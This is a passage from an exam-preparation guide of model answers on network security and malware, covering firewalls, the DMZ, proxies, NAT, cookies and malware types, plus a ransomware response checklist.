    | 2 | Internal LAN | Internet | HTTP, HTTPS | ALLOW |
    | 3 | Internet | Internal LAN | any | DENY |
    | 4 | any | any | any | DENY (implicit) |

    (c) Where the firewall is placed
    ```
                              INTERNET
                                  |
                          +---------------+
                          |    Router     |
                          +---------------+
                                  |
       ===================================================
       ||              F I R E W A L L                  ||  <- placed HERE:
       ===================================================     the single point
                 |                        |                    where the trusted
        +------------------+              |                    LAN meets the
        |      D M Z       |              |                    untrusted internet
        | Web  Mail  DNS   |              |
        +------------------+              |
                                  +---------------+
                                  |  Core Switch  |
                                  +---------------+
                           /        |        |        \
                        PC-1      PC-2    Printer   File server
                               (internal LAN)

    Why there: a firewall only works if it is the ONLY path between the two
    zones. A second, unfiltered link into the LAN - a spare modem, a rogue
    Wi-Fi access point - defeats it completely.
    ```
    - The firewall must be the single choke point between the internal network and the internet. If any path bypasses it, the whole control is void.
    - Large networks also place internal firewalls between segments — for example separating the branch network from the core banking network — so a breach in one zone cannot spread.

## 21. What is Stateful and Stateless Firewall? *[Dutch Bangla Bank Assistant Network/Hardware Engineer 2019 CMPCT 1159 (ET: BUET)]*

Answer:

    Stateless firewall
    - Examines each packet in isolation, with no memory of anything that came before.
    - Decisions are made purely on static header values: source IP, destination IP, ports, protocol.
    - It does not know whether a packet belongs to an existing conversation.
    - Return traffic must be permitted by an explicit manual rule, which forces administrators to open wide ranges and weakens security.

    Stateful firewall
    - Maintains a state table recording every active connection — source, destination, ports, sequence numbers and connection state.
    - When a packet arrives it is checked against this table. If it belongs to an established, approved session, it is allowed without re-evaluating the whole rule set.
    - Only the FIRST packet of a new connection is tested against the rules; the rest are matched by state.

    | Point | Stateless | Stateful |
    |---|---|---|
    | Connection tracking | None | Full state table |
    | Return traffic | Needs a manual rule | Allowed automatically |
    | Speed | Faster, lower memory | Slower, uses memory for the table |
    | Security | Weaker | Much stronger |
    | Detects out-of-state packets | No | Yes — an ACK with no matching SYN is dropped |
    | Protection against spoofing and some DoS | Poor | Good |
    | Rule complexity | High — rules for both directions | Lower — one rule covers the session |
    | Typical use | Router ACLs, very high-throughput filtering | Standard enterprise firewalls |

    Example showing the difference
    - A user browses a website. The stateful firewall sees the outbound request, records the session, and automatically allows the reply.
    - A stateless firewall has no record, so the administrator must permit all inbound traffic on high ports (1024-65535) — a huge and unnecessary exposure.

    - Practically all modern firewalls are stateful. Stateless filtering survives only as router ACLs where raw speed matters more than inspection depth.

   Stateful or stateless
   ![A firewall examining traffic crossing the network boundary against its rules](images/firewall-gfg.webp)

   *A **stateless** firewall judges every packet in isolation against static rules — fast, but it must leave return ports open. A **stateful** firewall keeps a **connection table**: once an outbound connection is approved, the matching replies are allowed automatically and anything that does not belong to a known connection is dropped. Stateful is safer and is the default in any modern firewall; stateless survives where raw speed matters, such as on a router ACL. (Diagram: GeeksforGeeks, "Introduction of Firewall in Computer Network".)*

## 22. What is DMZ? Explain with appropriate figure. *[NESCO Manager (Software) 2018 CMPCT 1207 (ET: N/A)]*

Answer: A DMZ (Demilitarized Zone) is a separate network segment placed between the untrusted internet and the trusted internal network. It hosts the servers that must be reachable from outside, keeping them isolated from internal systems.

    The name comes from the military idea of a neutral buffer zone between two opposing forces.

    Trust levels
    - Internet — untrusted
    - DMZ — semi-trusted
    - Internal LAN — trusted

    Figure — dual-firewall DMZ (screened subnet)
    ![A dual-firewall DMZ architecture: the untrusted internet, an external firewall, the semi-trusted DMZ containing the web, mail and DNS servers, an internal firewall, and the trusted internal LAN behind it](images/dmz-architecture.png)

    *A DMZ is a small network placed **between** the internet and the private LAN. The servers the public must reach live there, so that breaking into one of them still leaves the attacker outside the LAN. (Diagram: GeeksforGeeks, "What is DMZ (Demilitarized Zone)?".)*

    What goes in the DMZ
    - Web server, mail server, DNS server, FTP server, reverse proxy, VoIP gateway — anything that must accept connections from the internet.

    What NEVER goes in the DMZ
    - Databases, domain controllers, file servers, and any system holding sensitive internal data.

    Purpose and benefit
    - Public servers are the most exposed and therefore the most likely to be compromised.
    - If an attacker takes over the web server, they land in the DMZ — and the internal firewall stands between them and the core network.
    - Without a DMZ, that same compromise would put the attacker directly on the LAN alongside the database.

    Rule principles
    - Internet → DMZ: allow only specific service ports.
    - Internet → LAN: deny completely.
    - DMZ → LAN: deny by default; permit only one narrowly defined path if the application genuinely requires it.
    - LAN → DMZ and LAN → Internet: allowed under policy.

## 23. 5. (a) What is a proxy server? How does it protect a computer network? (5 marks) *[NTMC Assistant Maintenance Engineer (AME) 06.06.2022 (ET: BPSC)]*

Answer: A proxy server is a computer that sits between the users of a network and the internet, and sends their requests out on their behalf. It protects the network by hiding the inside IP addresses, filtering and blocking bad traffic and websites, scanning content for malware, controlling who can go online, and logging all requests.

What a proxy server is
- A user's request (for example, open a web page) first goes to the proxy, not straight to the website.
- The proxy sends the request to the website using its own IP address.
- The reply comes back to the proxy. The proxy checks it and then passes it to the user.
- So the outside world talks only to the proxy, never to the inside computers.

![A proxy server sits between the user's device and the internet; it masks the IP address, can bypass geo-blocks and helps secure data](images/proxy-server-gfg.webp)

*The device talks to the internet only through the proxy server.*

How it protects a computer network
- Hides internal IP addresses: outside servers see only the proxy's IP. An attacker cannot easily map or target inside machines.
- Content and URL filtering: the admin can block harmful, phishing or unwanted websites, and block file types such as `.exe`.
- Malware scanning: many proxies scan downloads and web pages for viruses before they reach the user.
- Access control: only signed-in, allowed users can go out to the internet, and only at allowed times.
- Logging and monitoring: every request is recorded. The security team can audit use and spot attacks or data leaks.
- Single controlled exit point: all web traffic goes through one place, so it is easy to watch and to apply security rules.
- Reverse proxy (in front of servers): it hides the real web servers, can stop some DDoS traffic and spreads load across servers.
- Caching: it keeps copies of often-used pages. This saves bandwidth and speeds up access (a performance gain, not a security one).

Example
In an office, all PCs use the proxy `10.0.0.5:8080`. A user clicks a phishing link. The proxy finds the site on its block list and shows "Access denied", so the PC never reaches the fake site.

Points to note
- A normal proxy does not encrypt traffic. A VPN encrypts it; a proxy mainly hides and filters.
- Forward proxy protects clients; reverse proxy protects servers.

## 24. সংক্ষেপে লিখ : (ক) Firewall *[Gas Transmission Company Limited Sub Assistant Engineer (CSE) 26.11.2021 (ET: BUET)]*

Answer: (Answered in English, as required for IT topics.) A firewall is a network security device or software that sits between a trusted network (our LAN) and an untrusted network (the Internet) and allows or blocks traffic according to a set of security rules.

![A firewall placed between the internal LAN and the Internet, filtering the traffic that passes between them](images/firewall-gfg.webp)

*Every packet between the internal network and the Internet must pass through the firewall.*

How it works
- The administrator writes rules, for example "allow TCP port 443 (HTTPS)", "block port 23 (Telnet)".
- The firewall checks each packet: source IP, destination IP, port number, protocol, and sometimes the content.
- If the packet matches an allow rule, it passes. Otherwise it is dropped.
- A good firewall ends with a "deny all" rule, so anything not allowed is blocked.

Main types
- Packet-filtering firewall: checks only header fields (IP, port, protocol). Fast but simple.
- Stateful inspection firewall: remembers open connections, so it allows only replies that belong to a real session.
- Proxy (application-level) firewall: stands in the middle; the client talks to the proxy, and the proxy talks to the server. It can read application data.
- Next-Generation Firewall (NGFW): adds deep packet inspection, application awareness and intrusion prevention (IPS).
- By form: hardware firewall (a box at the network edge) or software firewall (on one PC, like Windows Defender Firewall).

Functions
- Blocks unauthorized access from outside.
- Controls which services users can reach (for example blocking social media in an office).
- Hides internal addresses (often with NAT).
- Logs traffic for monitoring and audit.

Example
A bank allows only HTTPS (port 443) from the Internet to its web server in the DMZ and blocks all direct traffic to its database server.

Points to note
- A firewall does not remove viruses inside files; that is the job of antivirus.
- It cannot stop attacks that come from inside the network or through allowed ports.
- Rules are checked from top to bottom; the first match wins.

## 25. What is firewall? Difference between stateful inspection and new technology firewall (NTFW) *[Sonali Bank Assistant Database Administrator 09.01.2026]*

Answer: A firewall is a security device or software that sits between a trusted network and an untrusted network (like the internet) and allows or blocks traffic according to a set of rules. A stateful inspection firewall decides by checking packet headers and the state of each connection (layers 3–4), while a next-generation firewall (NGFW, written "NTFW" in the question) does all of that and also looks inside the data (deep packet inspection), knows the application and user, and has a built-in intrusion prevention system (IPS).

What is a firewall
- It works like a security guard at a gate: every packet is checked against the rules.
- Rules use source IP, destination IP, port and protocol (for example "allow TCP port 443 to the web server, deny everything else").
- It can be hardware (a box between the router and the LAN) or software (Windows Defender Firewall).

```
 Internet  --->  [ Firewall ]  --->  Bank LAN
 (untrusted)      allow / deny        (trusted)
```

Stateful inspection firewall
- It keeps a state table of every active connection (source/destination IP, ports, TCP state).
- A reply packet is allowed only if it belongs to a connection that was started from inside.
- So it stops fake packets that do not belong to any real session.
- But it does not read the data inside the packet, so it cannot tell Facebook from a banking app if both use port 443.

Next-generation firewall (NGFW)
- It includes stateful inspection, plus:
- Deep packet inspection (DPI): reads the payload to find malware or attacks.
- Application awareness: identifies the app (YouTube, Skype, Torrent) whatever port it uses.
- User identity: rules by user or group (from Active Directory), not only by IP.
- Built-in IPS, URL filtering, SSL/TLS inspection and threat-intelligence feeds.

| Point | Stateful inspection firewall | Next-generation firewall (NGFW) |
|---|---|---|
| OSI layers checked | Layers 3–4 (network, transport) | Layers 3–7 (up to application) |
| What it checks | IP, port, protocol, connection state | All of that + payload content |
| Application awareness | No (knows ports only) | Yes (knows the actual app) |
| User-based rules | No | Yes |
| Intrusion prevention (IPS) | No | Built in |
| Malware / URL filtering | No | Yes |
| Encrypted traffic inspection | No | Yes (SSL/TLS inspection) |
| Speed and cost | Faster, cheaper | Needs more CPU, costlier |
| Example | Basic router ACL with state table, `iptables` with conntrack | Palo Alto, Fortinet FortiGate, Cisco Firepower |

Points to note
- An NGFW is not a different idea; it is a stateful firewall with many extra security features in one box.
- Stateful firewalls protect against spoofed packets, but they miss attacks hidden inside allowed traffic (for example malware over port 443). That is the main reason banks use NGFWs.

## 26. Firewall rules Rules 1: A source destain B port is 89. Rules 2: A source destain B less than 443; Rules 3: A source destain B port is 443. So when a packet come form 443 is it accept or rejected the procedure “First inspection rules” explain it *[Sonali Bank Assistant Database Administrator 09.01.2026]*

Answer: Under first-match ("first inspection") processing, the firewall checks the rules from top to bottom and applies the first rule that matches. A packet from A to B on port 443 does not match Rule 1 (port 89) or Rule 2 (port less than 443, and 443 is not less than 443), so it matches Rule 3 (port 443). The packet gets Rule 3's action: if Rule 3 is an allow rule (the usual rule for HTTPS), the packet is accepted.

How "first match" works
- Rules are read in order: Rule 1, then Rule 2, then Rule 3.
- As soon as one rule matches, its action (accept or reject) is taken and checking stops.
- If no rule matches, the last hidden rule, the implicit deny ("deny all"), rejects the packet.

The rules in the question
```
Rule 1 : Source A -> Destination B, port = 89
Rule 2 : Source A -> Destination B, port < 443   (0 to 442)
Rule 3 : Source A -> Destination B, port = 443
(hidden) : anything else -> DENY
```

Checking the packet (A -> B, port 443)

| Order | Rule | Condition | 443 matches? | Result |
|---|---|---|---|---|
| 1 | Rule 1 | port = 89 | No | go to next rule |
| 2 | Rule 2 | port < 443 | No (443 is not less than 443) | go to next rule |
| 3 | Rule 3 | port = 443 | Yes | apply Rule 3's action, stop |

- So Rule 3 decides the packet.
- Port 443 is HTTPS, and in practice Rule 3 is written as an allow rule, so the packet is accepted.
- If Rule 3 were a deny rule, the same procedure would reject the packet.
- The question does not print the action (accept/deny) of each rule, so the answer is stated as "the action of Rule 3".

Why the rule order matters
- Suppose Rule 2 were written as `port <= 443` and set to deny. Then Rule 2 would match first, and the HTTPS packet would be rejected even though Rule 3 allows it. Rule 3 would never be reached (a "shadowed" rule).
- So specific rules (one exact port) should be placed above general rules (a range of ports).

Points to note
- First match wins; later rules are not checked.
- 443 is not "less than 443": watch the boundary in range rules.
- A packet that matches no rule is dropped by the implicit deny at the end.
- "Packet from 443" here is read as traffic from A to B on port 443 (the rules are about the port B listens on).

## 27. Write Short note: NAT, Ransomware, and Firewall. *[The Security Printing Corporation (Bangladesh) Ltd. Sub Assistant Maintenance Engineer 15.01.2022]*

Answer: NAT changes private IP addresses into a public IP address at the router, ransomware is malware that locks files and asks for money, and a firewall is a security system that allows or blocks network traffic by rules.

(a) NAT (Network Address Translation)
- Computers in an office use private IP addresses, such as `192.168.1.10`. These addresses cannot be used on the internet.
- The router replaces the private address with its public address when a packet goes out. It changes the address back when the reply comes in.
- The router remembers each change in a NAT table.

```
 PC 192.168.1.10 ---> [ Router with NAT ] ---> Internet
                      192.168.1.10 becomes 103.10.20.5
```

- Types: static NAT (one private to one public), dynamic NAT (a public address is taken from a pool), and PAT (many private addresses share one public address by using port numbers).
- Benefits: it saves public IPv4 addresses and hides the inside network.

(b) Ransomware
- Ransomware is a type of malware. It encrypts the files of a computer, so the owner cannot open them.
- Then it shows a message that asks for a ransom (money), usually in cryptocurrency, to give the key back.
- It enters through phishing email attachments, unsafe downloads, weak passwords, or software that is not updated. Example: WannaCry (2017).
- Prevention: keep an offline backup and test it, update the system, use antivirus and multi-factor authentication, and do not open unknown attachments.
- After an attack: disconnect the computer from the network at once and restore the files from a clean backup. Paying does not guarantee that the files will come back.

(c) Firewall
- A firewall is hardware or software that stands between a trusted inside network and an untrusted outside network, such as the internet.
- It checks every packet against a set of rules and then allows or blocks it.

![A firewall placed between the internal network and the internet, checking the traffic against its rules](images/firewall-gfg.webp)

*Only the traffic that matches an "allow" rule passes through the firewall.*

| Type of firewall | What it checks |
|---|---|
| Packet filtering | IP address, port and protocol of each packet |
| Stateful inspection | Also whether the packet belongs to an open connection |
| Proxy (application) | The content of the application data, such as HTTP |
| Next-generation (NGFW) | Applications, users and known attacks (built-in IPS) |

- Example rule: allow port 443 (HTTPS) and block port 23 (Telnet).

Points to note
- NAT hides inside addresses, but it is not a full firewall.
- A firewall alone cannot stop ransomware that a user opens from an email. Backup and user awareness are also needed.

## 28. Write down firewalls role and browser cookies role. *[Sonali Bank Ltd. Officer IT 2021 (ET: N/A)]*

Answer: A firewall protects a network or computer by checking all incoming and outgoing traffic and allowing only what the security rules permit. Browser cookies are small pieces of data that a website stores in the browser so that the site can remember the user.

Role of a firewall

![A firewall placed between the internal network and the internet, allowing or blocking traffic by its rules](images/firewall-gfg.webp)

- Traffic filtering: it checks each packet's IP address, port number and protocol against the rules, then allows or blocks it.
- Barrier: it stands between the trusted internal network and the untrusted internet.
- Stops unauthorised access: outsiders cannot reach closed ports or internal servers.
- Controls outgoing traffic: it can stop users from opening banned sites and stop malware from sending data out.
- Logging: it keeps a record of allowed and blocked traffic, which helps to find an attack.

Example of rules
```
ALLOW  any       -> web server   port 443   (HTTPS)
DENY   any       -> database     port 3306  (MySQL)
DENY   everything else
```

Role of browser cookies

HTTP is stateless, which means the server does not remember the earlier request. Cookies solve this.
```
Browser  -- login request ----------------->  Server
Browser  <-- Set-Cookie: session_id=abc123 -- Server
Browser  -- Cookie: session_id=abc123 ----->  Server   (user is remembered)
```
- Session management: keeps the user logged in and keeps items in the shopping cart.
- Personalisation: remembers choices such as language and dark mode.
- Tracking: records which pages a user visits, for analysis and advertisements.

Difference in one view

| Point | Firewall | Browser cookie |
|---|---|---|
| What it is | Hardware or software security system | Small text data (about 4 KB each) |
| Main work | Blocks unwanted traffic | Remembers user information |
| Where it stays | At the network edge or in the operating system | In the user's browser |
| Made by | Network administrator sets the rules | Website, through the `Set-Cookie` header |
| Security effect | Increases security | Can be a risk if stolen |

Points to note
- A cookie is data, not a program, so it cannot run or spread like a virus. But a stolen session cookie lets an attacker enter the account.
- Safe cookies use `HttpOnly` (JavaScript cannot read it), `Secure` (sent only over HTTPS) and `SameSite` (limits sending from other sites).
- A firewall does not replace antivirus. It checks traffic, not every file inside the computer.

# Malware & Security Threats (26)

## 1. Ransomware Incident Response: If a bank's branches experience a ransomware attack, outline the step-by-step actions an IT personnel / cybersecurity administrator should take. *[Combined Bank Assistant Network Engineer 16-10-2026]*

    Answer: If a ransomware attack strikes bank branches, IT personnel must immediately contain the spread, preserve evidence, neutralize the threat, and restore critical banking services following standard incident response phases:

    - Step 1: Immediate Isolation and Containment
      - Disconnect affected workstations and branch servers from the local network and WAN immediately (unplug Ethernet cables and disable Wi-Fi) to halt lateral movement.
      - Block WAN/VPN connections between the affected branches, central data center, and Core Banking System (CBS) to protect core databases.
      - Do not shut down or reboot compromised machines immediately; keep them powered on to preserve volatile RAM memory for forensic analysis.
    - Step 2: Triage and Threat Assessment
      - Identify the ransomware variant, encrypted file extensions, and ransom note.
      - Inspect firewall and proxy logs to identify Command-and-Control (C2) server IPs and block them at perimeter firewalls.
      - Check Active Directory domain controllers, backup servers, and shared network storage for signs of compromise.
    - Step 3: Eradication and Mitigation
      - Terminate rogue processes and disable compromised domain/user credentials across Active Directory.
      - Quarantine and wipe infected endpoint systems completely using clean OS images.
      - Patch the entry vulnerability (e.g. vulnerable VPN gateway, phishing attachment, or unpatched RDP port).
    - Step 4: Recovery and Restoration
      - Verify that existing data backups (offline, immutable, or air-gapped) are uninfected and intact before restoring.
      - Rebuild branch systems from verified golden images and restore database transaction data up to the last known clean recovery point.
      - Bring systems online in an isolated testing VLAN first to verify stability before reconnecting to the core banking network.
    - Step 5: Post-Incident Activity and Reporting
      - Report the incident to executive management, the CERT/SOC team, and regulatory authorities (Bangladesh Bank Cyber Security Alert/BGD e-GOV CIRT).
      - Document lessons learned, strengthen endpoint detection and response (EDR), and implement mandatory multi-factor authentication.

   Responding to ransomware
   ![The malware families including ransomware, which encrypts the victim's files and demands payment](images/malware-types-gfg.webp)

   *Order matters in the response: **isolate** the affected branches from the network immediately; **do not power off** (memory may hold keys); **identify** the variant and the entry point; **notify** management, the regulator and law enforcement; **restore** from the newest clean offline backup after rebuilding the hosts; **do not pay**; then close the hole that let it in and review backups, segmentation and MFA. (Diagram: GeeksforGeeks, "Types of Malware".)*

## 2. Differentiate between a Computer Virus and a Computer Worm based on how they spread and replicate across host networks. *[Officer (IT) 31 Jul 2026 bscs 02 (ET: N/A)]*

Answer: The essential difference is that a virus needs a HOST FILE and a USER ACTION to spread; a worm is self-contained and self-propagating.

   | Point | Virus | Worm |
   |---|---|---|
   | Host file required | Yes — it attaches to a program or document | No — it is a standalone program |
   | Execution trigger | Runs only when the infected file is opened | Runs by itself |
   | User action needed | Yes — the user must open or run the file | No — spreads automatically |
   | Replication method | Copies itself into other files on the same machine | Copies itself across the network to other machines |
   | Spread mechanism | Infected email attachment, USB drive, shared file | Exploits network and OS vulnerabilities directly |
   | Speed of spread | Slow — depends on humans sharing files | Extremely fast — can cover the internet in hours |
   | Network impact | Limited | Severe — consumes bandwidth heavily |
   | Primary effect | Corrupts or deletes files on the host | Consumes bandwidth and system resources; often installs a backdoor |
   | Examples | Melissa, CIH/Chernobyl, file infectors | Morris Worm, Blaster, Conficker, WannaCry (worm component) |

   How each spreads across a host network
   - Virus — it waits. A user must carry the infected file to another machine, or email it, or share it. Its spread rate is limited entirely by human behaviour.
   - Worm — it hunts. It scans for reachable hosts, tests them for a known vulnerability such as an unpatched SMB service, exploits it and copies itself across. No human is involved, which is why WannaCry reached 200,000 machines in 150 countries within a day.

   - Practical consequence: patching stops worms, because they depend on a specific vulnerability. User awareness stops viruses, because they depend on a person opening something.

   The families of malware
   ![The main types of malware — virus, worm, trojan horse, ransomware, spyware, adware, rootkit and botnet — with what distinguishes each](images/malware-types-gfg.webp)

   *A **virus** attaches itself to a host file or program and spreads only when a user runs that file — it needs human help. A **worm** is a standalone program that copies itself across the network on its own, using a vulnerability, with no user action at all. That difference — needs a host and a user, versus self-spreading — is why worms cause network-wide outages in minutes while a virus spreads at the speed of file sharing. (Diagram: GeeksforGeeks, "Types of Malware".)*

## 3. What is exfiltration? *[National Legal Aid Services Organization Assistant Maintenance Engineer 18.10.2025 CMPCT 1449 (ET: N/A)]*

Answer: Data exfiltration is the unauthorised transfer of data OUT of an organisation's systems to a location controlled by an attacker. It is the "theft" stage of a breach — the point at which a compromise turns into an actual data loss.

   Common exfiltration methods
   - Over the network — uploading to an external server, often over HTTPS so it blends with normal traffic.
   - DNS tunnelling — encoding stolen data inside DNS queries, which most firewalls allow out unrestricted.
   - Email — sending files to a personal or attacker-controlled address.
   - Cloud storage — uploading to Dropbox, Google Drive or a personal account.
   - Removable media — copying to a USB drive; a classic insider method.
   - Encrypted or steganographic channels — hiding data inside images or encrypted tunnels to evade inspection.
   - Slow drip — transferring small amounts over weeks to stay below alerting thresholds.

   Detection
   - DLP (Data Loss Prevention) systems inspecting outbound content.
   - Network traffic analysis — unusual outbound volume, connections to unknown destinations, transfers at odd hours.
   - UEBA (User and Entity Behaviour Analytics) — an employee suddenly accessing far more records than normal.
   - Egress filtering — blocking unnecessary outbound protocols and ports.

   Prevention
   - Encrypt data at rest so stolen files are useless, enforce least privilege, block or control USB ports, restrict outbound traffic to approved destinations, monitor DNS, and apply strict access logging.

   - Note the modern relevance: ransomware groups now exfiltrate BEFORE encrypting ("double extortion"), so having good backups no longer removes the leverage — the threat becomes publication rather than loss.

## 4. Software downloaded from internet and installed that is not malicious is called? *[BCC Assistant Programmer 11.11.2023 CMPCT 547 (ET: N/A)]*

Answer: Software downloaded and installed from the internet that is NOT malicious is called Freeware, Shareware or generally legitimate software, depending on its licensing.

   | Term | Meaning |
   |---|---|
   | Freeware | Free to use permanently, but the source code is not available. Example: Adobe Reader, Skype |
   | Shareware | Free to try for a limited period or with limited features, then payment is required. Example: WinRAR |
   | Open source software | Free AND the source code is available to inspect and modify. Example: Linux, Firefox, LibreOffice |
   | Freemium | Basic version free, advanced features paid |
   | Trialware / Demoware | Full features for a fixed trial period |

   - If the question intends the opposite of malware in general, the term is simply legitimate or benign software.
   - A related term worth knowing is PUP (Potentially Unwanted Program) — software that is not strictly malicious but is bundled unwanted with a download, such as toolbars and adware. It sits between legitimate software and malware.

## 5. একটি Virus ও Ransomware এর নাম লিখ? *[BTCL Junior Assistant Manager 2022 CMPCT 640 (ET: BUET)]*

Answer: (Answered in English, as required for IT topics.)

   A virus — **CIH (also called Chernobyl)**
   - Written in 1998 by Chen Ing-Hau in Taiwan. It infected Windows 95/98 executable files, and on its trigger date (26 April) it **overwrote the first megabyte of the hard disk** and attempted to erase the **BIOS flash chip**, which could leave the machine unable to boot at all.
   - It caused damage to an estimated 60 million computers worldwide and is remembered as one of the most destructive viruses ever written, because the damage was to the hardware's firmware, not just to data.
   - Other well-known viruses: **Melissa** (1999, spread through Word documents and email), **ILOVEYOU** (2000), **Michelangelo**, **Stoned**, and **Brain** (1986, the first PC virus).

   A ransomware — **WannaCry**
   - In May 2017 it infected more than **200,000 computers in about 150 countries within days**, encrypting the victims' files and demanding payment in Bitcoin.
   - It spread using **EternalBlue**, an exploit of a flaw in the Windows SMB file-sharing protocol — which is why it moved so fast: it needed **no user action at all**, only an unpatched machine on the network. Microsoft had released the patch two months earlier.
   - Its most publicised victim was the UK's National Health Service, where operations were cancelled.
   - Other well-known ransomware: **Petya** and **NotPetya**, **Ryuk**, **LockBit**, **CryptoLocker**, **REvil**.

   The distinction between them

| | Virus | Ransomware |
|---|---|---|
| What it is | malicious code that **attaches to a host file** and runs when that file runs | malware that **encrypts the victim's data** and demands payment for the key |
| Goal | damage, corruption, disruption | **money** |
| Needs user action | usually yes — the infected file must be opened | sometimes not (WannaCry spread by itself through a network flaw) |
| Data afterwards | may be destroyed | not destroyed — held hostage |
| Main defence | antivirus, patching, not running unknown files | **offline, tested backups**, patching, network segmentation |

   Points to note
   - Ransomware is a **category defined by its goal** (extortion), while virus, worm and trojan are categories defined by **how the malware spreads**. WannaCry was ransomware that spread like a **worm**.
   - The only reliable defence against ransomware is a **backup that is offline or immutable**. A backup the ransomware can reach will be encrypted too.

## 6. What is Trojan horse virus? *[CAAB Assistant Programmer (AP) 2022 CMPCT 726 (ET: N/A)]*

Answer: A Trojan horse is malware that DISGUISES itself as legitimate, useful software to trick the user into installing it. Once running, it performs malicious actions in the background.

   The name comes from the Greek legend of the wooden horse used to enter Troy — the danger is hidden inside something the victim willingly brings in.

   Key characteristics
   - Does NOT self-replicate. Unlike a virus or worm, it cannot spread on its own. This is why calling it a "Trojan horse virus" is technically incorrect — it is a distinct category of malware.
   - Requires user action — the victim must download and run it.
   - Appears useful — a free game, a cracked application, a fake antivirus, a codec, or an invoice attachment.

   What it does after installation
   - Opens a backdoor giving the attacker remote access.
   - Steals passwords, banking credentials and files.
   - Logs keystrokes.
   - Downloads further malware, including ransomware.
   - Enrols the machine in a botnet.

   Types
   - Backdoor Trojan, Banking Trojan (Zeus, Emotet), Downloader Trojan, Remote Access Trojan (RAT), Rootkit Trojan, DDoS Trojan, Fake antivirus (scareware).

   Prevention
   - Download software only from official sources, never install cracked or pirated applications, keep antivirus updated, do not open unexpected attachments, and enable a firewall to catch outbound backdoor connections.

## 7. Explain: Worm, Botnet, Ransomware and Trojan horse. *[SPCBL Assistant Maintenance Engineer 20.11.2021 CMPCT 874 (ET: N/A)]*

Answer:

    (a) Worm
    - A standalone malicious program that replicates itself and spreads across a network WITHOUT needing a host file or any user action.
    - It finds reachable machines, exploits a vulnerability (typically an unpatched network service) and copies itself across.
    - Effects: consumes bandwidth and system resources, often installs a backdoor or other payload.
    - Examples: Morris Worm (1988), Blaster, Conficker, WannaCry's propagation component.
    - Defence: prompt patching — worms depend on a specific known vulnerability.

    (b) Botnet
    - A network of compromised computers (called bots or zombies) under the remote control of an attacker through a command-and-control server.
    - The owners are usually unaware their machines are part of it.
    - Uses: launching DDoS attacks, sending spam, mining cryptocurrency, credential stuffing, and distributing further malware.
    - Modern botnets increasingly recruit poorly secured IoT devices — the Mirai botnet used cameras and routers with default passwords.
    - Defence: patching, changing default credentials, egress filtering, and monitoring for outbound C2 traffic.

    (c) Ransomware
    - Malware that encrypts the victim's files and demands payment, usually in cryptocurrency, for the decryption key.
    - Spread: phishing attachments, unpatched vulnerabilities, compromised RDP with weak passwords.
    - Double extortion is now standard — data is stolen before encryption, so the attacker can threaten publication even if backups exist.
    - Examples: WannaCry, Ryuk, LockBit, CryptoLocker.
    - Defence: offline and immutable backups with tested restores, patching, EDR, network segmentation, least privilege.

    (d) Trojan horse
    - Malware disguised as legitimate software, which the user installs voluntarily.
    - Does not self-replicate; relies entirely on deception.
    - Payload: backdoor access, credential theft, keylogging, downloading more malware.
    - Examples: Zeus and Emotet (banking Trojans), various Remote Access Trojans.
    - Defence: official download sources only, no pirated software, updated antivirus, and user awareness.

   Four kinds at once
   ![The types of malware, including virus, worm, trojan, ransomware, spyware and botnet, with their distinguishing behaviour](images/malware-types-gfg.webp)

   ***Worm** — self-replicating, spreads over the network alone. **Botnet** — a network of infected machines ("bots") taking orders from a command-and-control server, used for DDoS, spam and credential stuffing. **Ransomware** — encrypts the victim's files and demands payment for the key. **Trojan horse** — malicious code disguised as useful software; it does not self-replicate, it relies on the user installing it. (Diagram: GeeksforGeeks, "Types of Malware".)*

## 8. Computer এর Virus কি? *[BPSC Computer Operator 2021 CMPCT 780 (ET: N/A)]*

Answer: A computer virus is a malicious program that attaches itself to a legitimate file or program and replicates by inserting copies of itself into other files, damaging data or disrupting the system as it spreads.

   - VIRUS stands for Vital Information Resources Under Seize.
   - It cannot run on its own. The infected host file must be executed before the virus becomes active.

   How it spreads
   - Infected email attachments, USB drives, downloaded files, pirated software, and shared network folders.

   Types of virus
   - Boot sector virus — infects the boot sector of a disk.
   - File infector — attaches to executable files (`.exe`, `.com`).
   - Macro virus — hides in Word or Excel macros.
   - Polymorphic virus — changes its own code to evade signature detection.
   - Resident virus — installs itself in memory and infects files as they are opened.
   - Multipartite virus — infects both boot sector and files.

   Symptoms of infection
   - Slow performance, frequent crashes, unexpected pop-ups, files disappearing or changing size, programs starting on their own, and unusually high disk or network activity.

   Prevention
   - Install and update antivirus software, keep the operating system patched, avoid pirated software, scan USB drives before use, do not open unknown attachments, and keep regular backups.

## 9. Trojan Horse কি? *[BPSC Computer Operator 2021 CMPCT 781 (ET: N/A)]*

Answer: A Trojan horse is malware that pretends to be legitimate software so the user installs it voluntarily, and then performs harmful actions secretly in the background.

   Main characteristics
   - Disguised as a useful program — a game, utility, cracked software or an attachment that looks like an invoice.
   - Does NOT self-replicate — unlike a virus or worm, it cannot spread by itself. It relies entirely on tricking a person.
   - Runs hidden — the user often sees the promised functionality while the malicious payload runs unseen.

   What it does
   - Creates a backdoor for remote control, steals passwords and banking credentials, logs keystrokes, downloads additional malware, or joins the machine to a botnet.

   Example
   - A user downloads what appears to be a free PDF converter. It does convert PDFs — but it also installs a remote access tool that gives the attacker full control of the machine.

   Prevention
   - Use only official download sources, avoid cracked and pirated software, keep antivirus updated, do not open unexpected attachments, and use a firewall to detect the outbound connection a Trojan makes to its controller.

## 10. What is QR code? What is Rootkit and bootkit? *[BITAC Assistant Maintenance Engineer (ICT) 2021 CMPCT 820-821 (ET: BUET)]*

Answer:

   (a) QR code
   - QR = Quick Response code, a two-dimensional matrix barcode invented by Denso Wave in Japan in 1994.
   - It stores data in both directions (horizontal and vertical), so it holds far more than a linear barcode — up to about 7,000 digits or 4,300 alphanumeric characters.
   - It contains error correction, so it still scans correctly even when up to 30% of the code is damaged or obscured.
   - Uses: payment (Bangla QR, bKash), website links, Wi-Fi credentials, product tracking, tickets, contact cards.
   - Security risk — "quishing": a malicious QR code can lead to a phishing site or trigger a download. Since the destination is invisible to the eye, the user cannot check it before scanning.

   (b) Rootkit
   - Malware designed to gain and MAINTAIN privileged (root/administrator) access while HIDING its own presence from the user and from security software.
   - It achieves concealment by intercepting and altering system calls, so files, processes and network connections belonging to the attacker simply do not appear in normal listings.
   - Types by level: user-mode, kernel-mode, hypervisor, firmware and bootkit.
   - Very difficult to detect and often impossible to remove reliably — the safe response is to wipe and reinstall the operating system.

   (c) Bootkit
   - A specialised rootkit that infects the boot process itself — the MBR, VBR or UEFI firmware — so it loads BEFORE the operating system and before any antivirus.
   - Because it is already in control when the OS starts, it can hide from every security tool running inside that OS.
